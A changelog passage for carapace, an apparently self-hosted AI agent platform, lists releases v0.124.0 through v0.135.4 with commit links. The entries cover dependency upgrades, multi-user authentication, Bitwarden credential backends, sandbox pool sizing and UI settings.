- simplify
  ([`6910f0d`](https://github.com/thiesgerken/carapace/commit/6910f0d087cecf31c1d0690962d3939c607f0158))

- crc
  ([`9a5e034`](https://github.com/thiesgerken/carapace/commit/9a5e0348634e5ece3998403eed67d30a92ad5ea9))

- reduce CARAPACE_SANDBOX_WARM_POOL_SIZE from 2 to 1 for optimized resource usage
  ([`49a308f`](https://github.com/thiesgerken/carapace/commit/49a308fabcfa96563899143643d0228cd8aa3431))

- crc
  ([`65414cc`](https://github.com/thiesgerken/carapace/commit/65414cc21dfab20a6a4e223fdc63d0f093cc3e78))

- Merge branch 'main' into feature/warm-sandboxes
  ([`885c3ba`](https://github.com/thiesgerken/carapace/commit/885c3ba2a5ba60d24c25a3f79dec8a7e5db6473f))

- Merge branch 'main' into feature/warm-sandboxes
  ([`b5f934e`](https://github.com/thiesgerken/carapace/commit/b5f934efb648726fd25336bc7708c3be5a50033a))

## v0.135.4 (2026-06-03)


### Other


- Merge pull request #197 from thiesgerken/renovate/all-routine-dependencies
  ([`d457849`](https://github.com/thiesgerken/carapace/commit/d45784947105c55a3988c0a3acade6a532988cda))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates to df4cb1c
  ([`d457849`](https://github.com/thiesgerken/carapace/commit/d45784947105c55a3988c0a3acade6a532988cda))

- ⬆️ chore: upgrade all routine dependency updates to df4cb1c
  ([`4a838a2`](https://github.com/thiesgerken/carapace/commit/4a838a2054ec4539d83aca82b4b720fadab0c966))

## v0.135.3 (2026-06-03)


### Other


- Merge pull request #196 from thiesgerken/renovate/major-github-artifact-actions
  ([`41afbae`](https://github.com/thiesgerken/carapace/commit/41afbae9606e73899cadc4d8e987807adb487fbd))

- Merge pull request #198 from thiesgerken/renovate/astral-sh-setup-uv-8.x
  ([`6e7004f`](https://github.com/thiesgerken/carapace/commit/6e7004f68534bff5f2538783aa4e4ebdbd4700ca))

### ⬆️ Dependencies


- ⬆️ chore: upgrade GitHub Artifact Actions to v7.0.1
  ([`41afbae`](https://github.com/thiesgerken/carapace/commit/41afbae9606e73899cadc4d8e987807adb487fbd))

- ⬆️ chore: upgrade GitHub Artifact Actions to v7.0.1
  ([`e9b00dd`](https://github.com/thiesgerken/carapace/commit/e9b00dd29423a49cb79c881b35f6ad343db28d35))

- ⬆️ chore: upgrade astral-sh/setup-uv action to v8.2.0
  ([`6e7004f`](https://github.com/thiesgerken/carapace/commit/6e7004f68534bff5f2538783aa4e4ebdbd4700ca))

- ⬆️ chore: upgrade astral-sh/setup-uv action to v8.2.0
  ([`76863a5`](https://github.com/thiesgerken/carapace/commit/76863a55272562fab9fa36cd42656702343c11d9))

## v0.135.2 (2026-06-02)


### Other


- Merge pull request #192 from thiesgerken/renovate/all-routine-dependencies
  ([`2ceefd6`](https://github.com/thiesgerken/carapace/commit/2ceefd69e14f6cfdbe7e8a63e739c4b00dacff9e))

- Merge pull request #193 from thiesgerken/renovate/pnpm-11.x
  ([`ab53c14`](https://github.com/thiesgerken/carapace/commit/ab53c14d0fd6dc8cb156f5932eedfed729c176e8))

- 💚Merge pull request #195 from thiesgerken/feature/pr-builds
  ([`019c118`](https://github.com/thiesgerken/carapace/commit/019c118349b8da0a6f80307a9ae673bb0b968fee))

  💚 ci: publish pr docker images + helm chart

- fix hash
  ([`fb1f051`](https://github.com/thiesgerken/carapace/commit/fb1f051ffffbd0d72c2342002c71f11bcaaf581e))

- fix backend test
  ([`3268f35`](https://github.com/thiesgerken/carapace/commit/3268f353a7d18ccc4673cb74ddf3a738f2683825))

- add pretest
  ([`4d8369b`](https://github.com/thiesgerken/carapace/commit/4d8369b2c9c6099fbd11b8d95cd6882e70131238))

- 💚 ci: publish pr docker images + helm chart
  ([`3779fa5`](https://github.com/thiesgerken/carapace/commit/3779fa5a019a1073bc688c46a0d9f92229d41d09))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`2ceefd6`](https://github.com/thiesgerken/carapace/commit/2ceefd69e14f6cfdbe7e8a63e739c4b00dacff9e))

- ⬆️ chore: upgrade all routine dependency updates
  ([`1f080b2`](https://github.com/thiesgerken/carapace/commit/1f080b2f9a9ae7f2551be9dfe2bfa695cffa041e))

- ⬆️ chore: upgrade pnpm to 11.5.0
  ([`ab53c14`](https://github.com/thiesgerken/carapace/commit/ab53c14d0fd6dc8cb156f5932eedfed729c176e8))

- ⬆️ chore: upgrade pnpm to 11.5.0
  ([`26b6a2a`](https://github.com/thiesgerken/carapace/commit/26b6a2a15a4c4fe156f985917f83592a2bf67800))

## v0.135.1 (2026-06-02)


### 💄 UI/UX


- 💄 ui: use EmojiText component for session titles in ChatView and JobsView
  ([`5b8e1a9`](https://github.com/thiesgerken/carapace/commit/5b8e1a96f05550b698ad139059e756fc16a8caa9))

## v0.135.0 (2026-06-01)


### ✨ Features


- ✨ feat: if a tool output is too long, redirect it to a file
  ([`119a3ea`](https://github.com/thiesgerken/carapace/commit/119a3ea9a587f4137e64a4721f4a6b5740e3c130))

## v0.134.4 (2026-06-01)


### 🐛 Bug Fixes


- 🐛 fix: enable switching attended -> unattended again
  ([`f3ac0b2`](https://github.com/thiesgerken/carapace/commit/f3ac0b239b28e3672b81113865d72a904f3c07a3))

## v0.134.3 (2026-06-01)


### 🐛 Bug Fixes


- 🐛 fix: disable some caching for frontend and backend to avoid refresh loops
  ([`2ff5c95`](https://github.com/thiesgerken/carapace/commit/2ff5c955e81bd050a0201a486e4e88234e53f18a))

## v0.134.2 (2026-06-01)


### 🐛 Bug Fixes


- 🐛 fix: improve bundled skills
  ([`f72ac46`](https://github.com/thiesgerken/carapace/commit/f72ac46063b7882c4d72e4a5ce292acc4ad800ef))

## v0.134.1 (2026-06-01)


### 🐛 Bug Fixes


- 🐛 fix: initialize knowledge repo registry on startup
  ([`8b0cc34`](https://github.com/thiesgerken/carapace/commit/8b0cc34b23a7c6374cd49fd5f9f7e41b57e67612))

### Other


- 📋 docs: fix ci badge
  ([`ff2461c`](https://github.com/thiesgerken/carapace/commit/ff2461c1e18351ca907784bb19469e75cb6494e6))

- 📋 docs: fix ci badge
  ([`d8ab672`](https://github.com/thiesgerken/carapace/commit/d8ab672947ad2909e90566c063d8df6af7803c4a))

- 📋 docs: fix ci badge
  ([`24a9837`](https://github.com/thiesgerken/carapace/commit/24a9837e5cd97be81aad341a43716680cbc5957f))

- 📋 docs: fix ci badge
  ([`7901154`](https://github.com/thiesgerken/carapace/commit/7901154eb305c4c0896f568ce7b74462c02531a2))

## v0.134.0 (2026-05-31)


### ✨ Features


- ✨Merge pull request #190 from thiesgerken/feature/individual-knowledge
  ([`c9ebece`](https://github.com/thiesgerken/carapace/commit/c9ebecec8ceb31240bc2a95edaf6c8439cbbf00f))

- ✨ feat: individual knowledge repos per user
  ([`c9ebece`](https://github.com/thiesgerken/carapace/commit/c9ebecec8ceb31240bc2a95edaf6c8439cbbf00f))

- ✨ feat: individual knowledge repos per user
  ([`b40496e`](https://github.com/thiesgerken/carapace/commit/b40496e81315712df22ca9ea98d8546baaefb96d))

### Other


- fix: update knowledge directory resolution to use "knowledges"
  ([`d303d4e`](https://github.com/thiesgerken/carapace/commit/d303d4e10dc2f93e3c1de36035720b495fae78b3))

- auth review issues
  ([`70f2e05`](https://github.com/thiesgerken/carapace/commit/70f2e05f7aaf3ecb5f61a302ae5017fd14c48e85))

- crc
  ([`7589e32`](https://github.com/thiesgerken/carapace/commit/7589e32b0414424c85aebcd556d2c2df8f1cf00e))

- test warnings
  ([`bec7fe1`](https://github.com/thiesgerken/carapace/commit/bec7fe1d1440eeca4c32fe558afb61c67606f434))

- fix tests
  ([`4f92472`](https://github.com/thiesgerken/carapace/commit/4f92472915a9af5095ab0aed42f1b1cd7b61dc6a))

- crc
  ([`735cf33`](https://github.com/thiesgerken/carapace/commit/735cf33e9430f7200c9a040556427e5fdc58b70d))

- fixes
  ([`4a73740`](https://github.com/thiesgerken/carapace/commit/4a73740fc6efff9d4ebc5d47a03b0941523126f6))

- fixes
  ([`76fa463`](https://github.com/thiesgerken/carapace/commit/76fa463768a4c6069c01d8bf6bd1fb4dc22f5a4c))

## v0.133.1 (2026-05-31)


### 🐛 Bug Fixes


- 🐛 fix: introduce strict username patterns
  ([`d41bcb9`](https://github.com/thiesgerken/carapace/commit/d41bcb9c39aa2dc26d510267d25b179b6bab8b4a))

## v0.133.0 (2026-05-31)


### 🐛 Bug Fixes


- 🐛 fix: update defaultMode for nginx-auth secret to 0444
  ([`b98c11e`](https://github.com/thiesgerken/carapace/commit/b98c11e1b71154c6780b2eda57e5084e706e824f))

### ✨ Features


- ✨ feat: add configurable probes for Bitwarden and nginx in values.yaml
  ([`56858db`](https://github.com/thiesgerken/carapace/commit/56858db0d80e28f6b13e15d6f05c32a551fa552a))

## v0.132.1 (2026-05-31)


### 🐛 Bug Fixes


- 🐛 fix: update defaultMode for nginx-auth secret to 0440
  ([`8b9f08f`](https://github.com/thiesgerken/carapace/commit/8b9f08ff540aa35507ab4eebfaf4ed4d2d164916))

## v0.132.0 (2026-05-31)


### ✨ Features


- ✨Merge pull request #189 from thiesgerken/feat/openrouter
  ([`dd8ebfe`](https://github.com/thiesgerken/carapace/commit/dd8ebfe8e01a93f7132f3facdb93f6e9c8cb313f))

- ✨ feat: support openrouter + fix small issues with model editing
  ([`dd8ebfe`](https://github.com/thiesgerken/carapace/commit/dd8ebfe8e01a93f7132f3facdb93f6e9c8cb313f))

- ✨ feat: support openrouter + small issues with model editing
  ([`d4306ec`](https://github.com/thiesgerken/carapace/commit/d4306ec2b75f4355c823521467a427b9584fd264))

### Other


- crc
  ([`1c970b7`](https://github.com/thiesgerken/carapace/commit/1c970b73da257a01abec1f79eb6595be51019973))

- sort models
  ([`b18b441`](https://github.com/thiesgerken/carapace/commit/b18b4415ca56ea462c0e59c47e0e9bc453aecd30))

- add second settings link
  ([`a949300`](https://github.com/thiesgerken/carapace/commit/a9493004f68bf36f7186c82e9c43cd23054bee0a))

- new model on top
  ([`e716283`](https://github.com/thiesgerken/carapace/commit/e71628364100156d1ad39c79e6d3630c6687fc19))

- fallback pricing
  ([`f8367ba`](https://github.com/thiesgerken/carapace/commit/f8367ba27a704839fd8616a33aa3225133c018f3))

- take usage from response if possible and better colors
  ([`b2b6cbc`](https://github.com/thiesgerken/carapace/commit/b2b6cbcfbae569b3b3de5b7d1a7908534001eed7))

- 📋 docs: update stale docs that didn't reflect config or multi user changes
  ([`723759c`](https://github.com/thiesgerken/carapace/commit/723759c351a3b940437d9a86b9b8bccc40f09e90))

### 🐛 Bug Fixes


- 🐛 improve i18n a bit
  ([`19c0a59`](https://github.com/thiesgerken/carapace/commit/19c0a59b04a666ab5517f5845098863d13269ae4))

## v0.131.1 (2026-05-30)


### 🐛 Bug Fixes


- 🐛 fix: do not auto fill git token + use WriteOnlyPasswordInput component there
  ([`21b070f`](https://github.com/thiesgerken/carapace/commit/21b070f16bd42639584a57314b086341799e295f))

## v0.131.0 (2026-05-30)


### ✨ Features


- ✨ feat: increase default probe delays in helm chart and make them configurable
  ([`34d2a61`](https://github.com/thiesgerken/carapace/commit/34d2a615d38458377010f906394c2de0edb97972))

## v0.130.1 (2026-05-30)


### 🐛 Bug Fixes


- 🐛 fix: sender check for _on_reaction handling in matrix channel
  ([`2c0a9f1`](https://github.com/thiesgerken/carapace/commit/2c0a9f185e150327ad8f81ad6ad6e8cf483133ad))

## v0.130.0 (2026-05-30)


### ✨ Features


- ✨Merge pull request #187 from thiesgerken/feature/editable-platform-config
  ([`866ea57`](https://github.com/thiesgerken/carapace/commit/866ea578564b8e26b00580b23f5165748ddb080e))

- ✨ feat: make config adjustable from ui
  ([`866ea57`](https://github.com/thiesgerken/carapace/commit/866ea578564b8e26b00580b23f5165748ddb080e))

- ✨ feat: make config adjustable from ui
  ([`bbf899c`](https://github.com/thiesgerken/carapace/commit/bbf899c1f0d754e545cddd63383a316452047fff))

### 🐛 Bug Fixes


- 🐛 fix: clear provider-specific model fields
  ([`57601d2`](https://github.com/thiesgerken/carapace/commit/57601d2845f64b38c53b747881719ddfd31df334))

- 🐛 fix: constrain platform model secret fields
  ([`0705c83`](https://github.com/thiesgerken/carapace/commit/0705c83d12705d8a19bc7333c3d32ce7ca38e33e))

- 🐛 fix: preserve disk platform config fields
  ([`fd5891c`](https://github.com/thiesgerken/carapace/commit/fd5891c6cd707952d2023986da0f1e670e5ced43))

- 🐛 fix: honor read-only platform config
  ([`cf33dac`](https://github.com/thiesgerken/carapace/commit/cf33dacda2e2d3d00143bed425a7eb209441dbfc))

- 🐛 fix: address platform settings review comments
  ([`f6b6532`](https://github.com/thiesgerken/carapace/commit/f6b6532088ef284188ecf7ba030d14dad2cc91bc))

### Other


- update platform settings UI with enhanced model display and badge functionality
  ([`9cb617b`](https://github.com/thiesgerken/carapace/commit/9cb617b22aa5537b3efc3c4890c768df2143fa0b))

- update configuration paths and remove deprecated PVC for config
  ([`fc98b30`](https://github.com/thiesgerken/carapace/commit/fc98b30d3177645564fcbc6bdbafbdcda80f4580))

## v0.129.1 (2026-05-30)


### Other


- Merge pull request #188 from thiesgerken/renovate/pnpm-11.x
  ([`103cb83`](https://github.com/thiesgerken/carapace/commit/103cb83e90d67da0a3b853f447377903a56c7ef4))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.4.0
  ([`103cb83`](https://github.com/thiesgerken/carapace/commit/103cb83e90d67da0a3b853f447377903a56c7ef4))

- ⬆️ chore: upgrade pnpm to 11.4.0
  ([`701e54e`](https://github.com/thiesgerken/carapace/commit/701e54e84625e068489ff654b4e06c9ecbd5323f))

## v0.129.0 (2026-05-30)


### ✨ Features


- ✨Merge pull request #186 from thiesgerken/feature/editable-settings
  ([`eb83ae9`](https://github.com/thiesgerken/carapace/commit/eb83ae99070e02ece6178c58a294f04d10064f6a))

- ✨ feat: make user settings editable
  ([`eb83ae9`](https://github.com/thiesgerken/carapace/commit/eb83ae99070e02ece6178c58a294f04d10064f6a))

- ✨ feat: make user settings editable
  ([`d848aa8`](https://github.com/thiesgerken/carapace/commit/d848aa88c399c4281247b62f3e576973d4ba6f5e))

### Other


- feat: enhance user settings management with credential handling and validation
  ([`d342760`](https://github.com/thiesgerken/carapace/commit/d342760a0b02854ccf001b535d07d43a7b91a8e5))

- feat: implement matrix token management during user settings update
  ([`4a35c7e`](https://github.com/thiesgerken/carapace/commit/4a35c7ed017cb1219757782006b353ff01199f6e))

- feat: add current model description to defaults in settings and enhance user settings view
  ([`8d592ab`](https://github.com/thiesgerken/carapace/commit/8d592ab797a2ab8d8399be2e8ca34e00f91ce290))

- feat: update translations for account and cost labels in German and English
  ([`1e2b4fb`](https://github.com/thiesgerken/carapace/commit/1e2b4fbf7052a19b2f1c44b0ed0cf7a49dbd6d24))

- crc
  ([`b0e2ecd`](https://github.com/thiesgerken/carapace/commit/b0e2ecd074c730951958f52e93e66355ca72b257))

- refactor: remove unused clearGitToken field and related logic from user settings
  ([`ed8bd64`](https://github.com/thiesgerken/carapace/commit/ed8bd64612fa0d609af371a7403f0c199745c489))

- feat: enhance password input fields with autocomplete and ignore attributes
  ([`5307ed1`](https://github.com/thiesgerken/carapace/commit/5307ed1bcda89b1b0c2ebf2eb411f8fb09f17b21))

- Refactor user settings field to include help tooltip and update file path hint to tooltip
  ([`b8a30bb`](https://github.com/thiesgerken/carapace/commit/b8a30bbcdf740906f79b69eef8209c65be5d45b0))

- Add account settings localization and enhance user settings view
  ([`0fe5fda`](https://github.com/thiesgerken/carapace/commit/0fe5fda4dd33e7af19e0963bc5ac7abb29aa35ab))

  - Introduced German translations for account settings, including status messages, notices, errors, sections, fields, defaults, placeholders, hints, tooltips, actions, and credential types.
  - Updated the user settings view to utilize the new translations, improving accessibility for German-speaking users.
  - Refactored credential backend handling to support dynamic addition and removal of credential types (file and Bitwarden).
  - Enhanced input components for better user experience, including multi-select for allowed rooms and users, and improved password handling.

- crc, flatten cred settings caps
  ([`6bf64a4`](https://github.com/thiesgerken/carapace/commit/6bf64a4392eb368f8749990e9372946ff4893172))

- reload if needed
  ([`02dc74b`](https://github.com/thiesgerken/carapace/commit/02dc74b80f6e0c471ed88330afee5647bc89e5d0))

### 🐛 Bug Fixes


- 🐛 fix: serialize settings runtime updates
  ([`a435036`](https://github.com/thiesgerken/carapace/commit/a435036771b1d71479fba7d8b2eedfc9bc3f2a67))

- 🐛 fix: harden editable settings reloads
  ([`5edee8e`](https://github.com/thiesgerken/carapace/commit/5edee8e21d14b1a84b1182c5f5a2548984af539e))

## v0.128.1 (2026-05-30)


### Other


- Merge pull request #183 from thiesgerken/renovate/all-routine-dependencies
  ([`41f5670`](https://github.com/thiesgerken/carapace/commit/41f5670733c04aa0e8fa9300b9d816b2df490cbe))

- Merge pull request #185 from thiesgerken/renovate/redis-8.x
  ([`69d6882`](https://github.com/thiesgerken/carapace/commit/69d6882e965622d9893f9c3284ec32f2ee9426e3))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`41f5670`](https://github.com/thiesgerken/carapace/commit/41f5670733c04aa0e8fa9300b9d816b2df490cbe))

- ⬆️ chore: upgrade all routine dependency updates
  ([`dde1cd5`](https://github.com/thiesgerken/carapace/commit/dde1cd5bf70f4e11f681212ba9073d51ed79b8be))

- ⬆️ chore: upgrade redis to 8.0.0
  ([`69d6882`](https://github.com/thiesgerken/carapace/commit/69d6882e965622d9893f9c3284ec32f2ee9426e3))

- ⬆️ chore: upgrade redis to 8.0.0
  ([`929a732`](https://github.com/thiesgerken/carapace/commit/929a732a7834d09bad05c8bec8a60ce57785d253))

## v0.128.0 (2026-05-27)


### ✨ Features


- ✨Merge pull request #184 from thiesgerken/feature/no-global-creds-disable-file-backend
  ([`df07178`](https://github.com/thiesgerken/carapace/commit/df071787138e52c18a254db15f47ce11fb3f76f9))

- ✨ feat: no global credential config + disable file cred backend by default
  ([`df07178`](https://github.com/thiesgerken/carapace/commit/df071787138e52c18a254db15f47ce11fb3f76f9))

- ✨ feat: no global credential config + disable file cred backend by default
  ([`a98e9eb`](https://github.com/thiesgerken/carapace/commit/a98e9eb556710d9f81c84884d094b5c8eb4c634d))

### Other


- thies -> alice
  ([`95e439f`](https://github.com/thiesgerken/carapace/commit/95e439f7c8c61b28d3776bb39f36120c7e0477d7))

- 8087 -> 80
  ([`fca7b68`](https://github.com/thiesgerken/carapace/commit/fca7b68a2603605ff3e81ca1ee59991306a73daf))

## v0.127.0 (2026-05-27)


### Other


- Merge pull request #181 from thiesgerken/renovate/all-routine-dependencies
  ([`3464bfd`](https://github.com/thiesgerken/carapace/commit/3464bfd2d6521f673b9809f5c56fff8a8e26c50b))

- Merge pull request #182 from thiesgerken/renovate/pnpm-11.x
  ([`01ad8b1`](https://github.com/thiesgerken/carapace/commit/01ad8b1170dd46c1ec6e990e2501000a8f2a8102))

- remove sidecar mode
  ([`f5eb3e1`](https://github.com/thiesgerken/carapace/commit/f5eb3e1bce5708abea70ba2a1e25144f7cbe2061))

### ⬆️ Dependencies


- ⬆️ chore: upgrade redis:8-alpine Docker digest to ad0a6ef
  ([`3464bfd`](https://github.com/thiesgerken/carapace/commit/3464bfd2d6521f673b9809f5c56fff8a8e26c50b))

- ⬆️ chore: upgrade redis:8-alpine Docker digest to ad0a6ef
  ([`882f9ef`](https://github.com/thiesgerken/carapace/commit/882f9ef150b829dfb59a35daf99284b1a4285f08))

- ⬆️ chore: upgrade pnpm to 11.3.0
  ([`01ad8b1`](https://github.com/thiesgerken/carapace/commit/01ad8b1170dd46c1ec6e990e2501000a8f2a8102))

- ⬆️ chore: upgrade pnpm to 11.3.0
  ([`6140c72`](https://github.com/thiesgerken/carapace/commit/6140c72ea8b4b9b12ff4658381f6fe83ddb19f2f))

### ✨ Features


- ✨Merge pull request #180 from thiesgerken/feat/bw-standalone
  ([`6965e1e`](https://github.com/thiesgerken/carapace/commit/6965e1eecbd131f80180f6240c099c2d4ac5d6b7))

- ✨ feat: use standalone Bitwarden instances with HTTP Basic Auth
  ([`6965e1e`](https://github.com/thiesgerken/carapace/commit/6965e1eecbd131f80180f6240c099c2d4ac5d6b7))

- ✨ feat: Add support for standalone Bitwarden instances with HTTP Basic Auth
  ([`02ed3be`](https://github.com/thiesgerken/carapace/commit/02ed3befb01324e569f1519fca66f4bca57da152))

  - Introduced new Helm template for Bitwarden deployment in standalone mode, including Nginx proxy configuration.
  - Updated values.yaml to include configuration for Nginx image and Bitwarden instances.
  - Enhanced Bitwarden backend to support HTTP Basic Auth for user-specific configurations.
  - Implemented credential registry handling for user-specific sessions.
  - Added tests for Bitwarden backend authentication and user configuration redaction.
  - Updated documentation to reflect changes in credential backend configuration and usage.

### 🐛 Bug Fixes


- 🐛 fix: separate KeyError handling in fetch_credential to return 403 for missing user vs 404 for missing credential
  ([`2f353a0`](https://github.com/thiesgerken/carapace/commit/2f353a005d076a1cc08ea3d06df7b5adc600462c))

  Applied via @cursor push command

- 🐛 fix: separate KeyError handling in fetch_credential to return 403 for missing user vs 404 for missing credential
  ([`27c08a5`](https://github.com/thiesgerken/carapace/commit/27c08a541759e6e924fa068e9a428bb19a29e1cd))

- 🐛 fix: Update Bitwarden proxy configuration to enforce port restrictions for standalone instances
  ([`cbfdf25`](https://github.com/thiesgerken/carapace/commit/cbfdf252336baf8347c9b57911a968917a2c46e2))

## v0.126.1 (2026-05-26)


### Other


- force ci
  ([`bf8ebb0`](https://github.com/thiesgerken/carapace/commit/bf8ebb06fe670c68330a5b648fcdf5f0a19049c9))

### 🐛 Bug Fixes


- 🐛 fix: force a release
  ([`5b40c04`](https://github.com/thiesgerken/carapace/commit/5b40c04ebf74d890f36bf738bf97917403366245))

### ♻️ Refactoring


- ♻️Merge pull request #179 from thiesgerken/feature/remove-user-upgrade
  ([`7c4d946`](https://github.com/thiesgerken/carapace/commit/7c4d94652c6c14fdf11027c5b7242320f681d2cc))

- ♻️ refactor: migrate Git configuration to user records and remove global Git settings
  ([`7c4d946`](https://github.com/thiesgerken/carapace/commit/7c4d94652c6c14fdf11027c5b7242320f681d2cc))

- ♻️ refactor: migrate Git configuration to user records and remove global Git settings
  ([`4dfc589`](https://github.com/thiesgerken/carapace/commit/4dfc589229b5b83b0019fe27e0fed92237ce616f))

## v0.126.0 (2026-05-26)


### ✨ Features


- ✨🔥Merge pull request #178 from thiesgerken/feature/remove-user-upgrade
  ([`e1b7ec0`](https://github.com/thiesgerken/carapace/commit/e1b7ec041e2e5494f71686f444b9dd74e7c99843))

- ✨🔥 feat: remove upgrade-data-to-user functionality, make user non-optional everywhere
  ([`e1b7ec0`](https://github.com/thiesgerken/carapace/commit/e1b7ec041e2e5494f71686f444b9dd74e7c99843))

- ✨ feat: remove upgrade-data-to-user functionality, make user non-optional everywhere
  ([`a377742`](https://github.com/thiesgerken/carapace/commit/a377742ec8ddbab50f1a17ae214632bba05179c8))

### Other


- refactor user configuration and remove secret source objects for Git and Matrix settings
  ([`3262305`](https://github.com/thiesgerken/carapace/commit/32623053816dfaa7b3c0951e90f38659eb4213b5))

- readd port mapping for carapace service in docker-compose
  ([`73db07a`](https://github.com/thiesgerken/carapace/commit/73db07a3d9dee9575ba475cb48b9a3b33e586749))

- adjust roadmap
  ([`f811707`](https://github.com/thiesgerken/carapace/commit/f8117073138ad863bf0688b15a587a53eb1b15b7))

## v0.125.4 (2026-05-25)


### 🐛 Bug Fixes


- 🐛 fix: add types-docker dependency to project
  ([`55e5887`](https://github.com/thiesgerken/carapace/commit/55e588702f2acc0b47aa1554658b86cb317e64e7))

## v0.125.3 (2026-05-25)


### 🐛 Bug Fixes


- 🐛Merge pull request #177 from thiesgerken/fix/compose-proxy
  ([`ec22c17`](https://github.com/thiesgerken/carapace/commit/ec22c17518cb661236150961c94d200cf6418728))

- 🐛 fix: add reverse proxy to compose deployment
  ([`ec22c17`](https://github.com/thiesgerken/carapace/commit/ec22c17518cb661236150961c94d200cf6418728))

- 🐛 fix: reorder docker import statements for consistency
  ([`d842148`](https://github.com/thiesgerken/carapace/commit/d8421487689957810f07c893996d60123f086557))

- 🐛 fix: add reverse proxy to compose deployment
  ([`d66d5f4`](https://github.com/thiesgerken/carapace/commit/d66d5f410a111214e1fc8f9a8fac0edb426fab31))

## v0.125.2 (2026-05-25)


### 🐛 Bug Fixes


- 🐛 fix: update username placeholder in localization files for consistency
  ([`5f3cb6d`](https://github.com/thiesgerken/carapace/commit/5f3cb6d94b91a0a553b52d440a9efdb36f86d646))

## v0.125.1 (2026-05-25)


### Other


- Merge pull request #169 from thiesgerken/renovate/pnpm-11.x
  ([`e9e96c7`](https://github.com/thiesgerken/carapace/commit/e9e96c7583d3865a1e6adcaec6fe7533289b4594))

- Merge pull request #172 from thiesgerken/renovate/all-routine-dependencies
  ([`4eb04dd`](https://github.com/thiesgerken/carapace/commit/4eb04dd5163d60be2cf5b340a7e8e1f5f1ad0bbb))

- Merge pull request #174 from thiesgerken/renovate/katex-0.x
  ([`7838576`](https://github.com/thiesgerken/carapace/commit/7838576625191d3667b5454614c5be47e259be62))

- Merge pull request #176 from thiesgerken/fix/session-pruning-retains-revoked
  ([`3eaf228`](https://github.com/thiesgerken/carapace/commit/3eaf228e3bf23786dd127de89b74ee3abceef0e9))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.2.2
  ([`e9e96c7`](https://github.com/thiesgerken/carapace/commit/e9e96c7583d3865a1e6adcaec6fe7533289b4594))

- ⬆️ chore: upgrade pnpm to 11.2.2
  ([`dcb7264`](https://github.com/thiesgerken/carapace/commit/dcb726412522de4289db3eaacb90a9736ecf43af))

- ⬆️ chore: upgrade nginx:alpine Docker digest to 8b1e787
  ([`4eb04dd`](https://github.com/thiesgerken/carapace/commit/4eb04dd5163d60be2cf5b340a7e8e1f5f1ad0bbb))

- ⬆️ chore: upgrade nginx:alpine Docker digest to 8b1e787
  ([`0e165d5`](https://github.com/thiesgerken/carapace/commit/0e165d5ad9d198f042f7af1044deaeecb3ffa4fb))

- ⬆️ chore: upgrade katex to 0.17.0
  ([`7838576`](https://github.com/thiesgerken/carapace/commit/7838576625191d3667b5454614c5be47e259be62))

- ⬆️ chore: upgrade katex to 0.17.0
  ([`ffae414`](https://github.com/thiesgerken/carapace/commit/ffae4146b47ad14c6aba035da5dbd59d85f79728))

### 🐛 Bug Fixes


- 🐛 fix: revoked session pruning audit trail
  ([`3eaf228`](https://github.com/thiesgerken/carapace/commit/3eaf228e3bf23786dd127de89b74ee3abceef0e9))

- 🐛 fix: retain revoked session audit trail
  ([`12d5be2`](https://github.com/thiesgerken/carapace/commit/12d5be27f55ce72bfa1b4f0cc067197c2c609a4c))

## v0.125.0 (2026-05-25)


### ✨ Features


- ✨Merge pull request #175 from thiesgerken/feature/same-origin-frontend-backend
  ([`ad8a2f3`](https://github.com/thiesgerken/carapace/commit/ad8a2f3ea265c4f8dc8fb0d6ccd2a83daba2e1ea))

- ✨ Use same-origin backend for frontend
  ([`ad8a2f3`](https://github.com/thiesgerken/carapace/commit/ad8a2f3ea265c4f8dc8fb0d6ccd2a83daba2e1ea))

- ✨ feat: use same-origin frontend backend
  ([`6c0c799`](https://github.com/thiesgerken/carapace/commit/6c0c799f609b67929d7c6f71baaebffaeefd2ecb))

## v0.124.0 (2026-05-25)


### ✨ Features


- ✨Merge pull request #173 from thiesgerken/feature/multi-user-auth
  ([`7f53bbd`](https://github.com/thiesgerken/carapace/commit/7f53bbdc06db9d1d989653739853e5677e073166))

- ✨ User Support
  ([`7f53bbd`](https://github.com/thiesgerken/carapace/commit/7f53bbdc06db9d1d989653739853e5677e073166))

- ✨ feat: add admin user deletion
  ([`6f06272`](https://github.com/thiesgerken/carapace/commit/6f062723d3dccdd3ebc4078f1fdd4239805d78f4))

- ✨ feat: embed platform admin settings
  ([`5d32374`](https://github.com/thiesgerken/carapace/commit/5d323744fe061da5fa3f753046199bab1b17af25))

- ✨ feat: add admin data upgrade action
  ([`18327a6`](https://github.com/thiesgerken/carapace/commit/18327a6cd5bb900642031e8b6cafaeb781a8bfd0))

- ✨ feat: add admin users page
  ([`83ef362`](https://github.com/thiesgerken/carapace/commit/83ef362e216528468cf063be10a78637511d0f70))

- ✨ feat: add multi-user cookie auth
  ([`9637ae7`](https://github.com/thiesgerken/carapace/commit/9637ae789bdd5c31469fd79619d4db45a01d566a))

### 🐛 Bug Fixes


- 🐛 fix: repair disabled bootstrap admin
  ([`a9841ca`](https://github.com/thiesgerken/carapace/commit/a9841ca77fcf14461500fb599bea8c73eb2c5e13))

- 🐛 fix: return to login on auth expiry
  ([`c1a466a`](https://github.com/thiesgerken/carapace/commit/c1a466a3da08d6ef2f2dc85a3b085195416a46cf))

- 🐛 fix: skip bootstrap when admins exist
  ([`594c06c`](https://github.com/thiesgerken/carapace/commit/594c06c55658bb3dca040765a074b27655f5793f))

- 🐛 fix: address multi-user auth review comments
  ([`5e57678`](https://github.com/thiesgerken/carapace/commit/5e576781512db46d3812ac6795bb70a05c909139))

- 🐛 fix: address auth ownership review comments
  ([`7cdb506`](https://github.com/thiesgerken/carapace/commit/7cdb5068a53045aa0a4eb54b74bf60f40e075dc0))

- 🐛 fix: clean up code formatting and improve readability in API functions
  ([`56a75e0`](https://github.com/thiesgerken/carapace/commit/56a75e01f8ea06f879535fd91442401795ba927c))

- 🐛 fix: handle auth review edge cases
  ([`c9bed88`](https://github.com/thiesgerken/carapace/commit/c9bed882b6f669911ca181e68bc8c42e3d8f194b))

- 🐛 fix: address multi-user review feedback
  ([`4ed57aa`](https://github.com/thiesgerken/carapace/commit/4ed57aad16306459b424c2a38ea6e8d9f22c2fcd))

### 💄 UI/UX


- 💄 style: make account logout icon-only
